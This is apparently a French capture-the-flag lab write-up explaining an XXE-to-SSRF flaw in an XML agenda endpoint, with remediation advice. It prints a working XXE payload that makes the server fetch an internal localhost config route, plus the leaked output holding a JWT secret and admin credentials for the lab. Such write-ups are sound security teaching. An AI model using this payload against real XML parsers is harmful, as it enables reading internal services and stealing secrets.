# Faille 07 — XXE → SSRF

**OWASP :** A05:2021 – Security Misconfiguration / A10 – SSRF
**Flag :** `FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}`

## De quoi il s’agit
Un parseur XML avec la **résolution d’entités externes activée** est une
primitive de Server-Side Request Forgery : on peut lui faire récupérer des URL
depuis la position réseau du *serveur*, y compris des services `localhost`
qu’un attaquant externe ne peut pas atteindre. Le journal de déploiement admet
que `defusedxml` a été « disabled temporarily ».

## Comment la faille fonctionne
1. Un indice dans `/staff/dashboard` pointe vers un endpoint interne,
   `/internal/config`, qui renvoie 403 aux appelants externes.

   ![indice](Resources/xxetossrf1.png)
   ![internal 403](Resources/xxetossrf5.png)

2. L’agenda accepte du XML. Nous définissons une entité externe pointant vers
   l’endpoint interne et nous l’affichons dans un champ :

   ```xml
   <!DOCTYPE agenda [ <!ENTITY xxe SYSTEM "http://127.0.0.1:4942/internal/config"> ]>
   <agenda><event><title>&xxe;</title><date>2042-01-15</date></event></agenda>
   ```

3. Le parseur la résout **côté serveur** et renvoie la config interne :

   ![config fuitée](Resources/xxetossrf6.png)

   ```json
   {"jwt_secret":"42network","pb_admin_email":"admin@42network.local",
    "pb_admin_password":"Darkly42Admin!","app_version":"1.0.0",
    "campus":"wilcity","darkly_flag":"FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}"}
   ```

`./exploit.sh` uploade le XML forgé.

## Conséquences
La requête la plus précieuse de l’audit — elle fuite le **secret de signature
JWT** (exploité dans la faille 13) *et* les **identifiants admin PocketBase**
(exploités dans la faille 08), ce qui fait s’effondrer la frontière de
confiance externe/interne.

## Comment cela aurait pu être évité (remédiation)
- **Réactiver `defusedxml`** (ou désactiver entièrement le traitement
  DTD/entités) dans le parseur XML.
- Filtrer en sortie le HTTP côté serveur pour que les processus de l’app ne
  puissent pas atteindre les endpoints internes ; ne jamais exposer de secrets
  via une route de config joignable par le serveur.
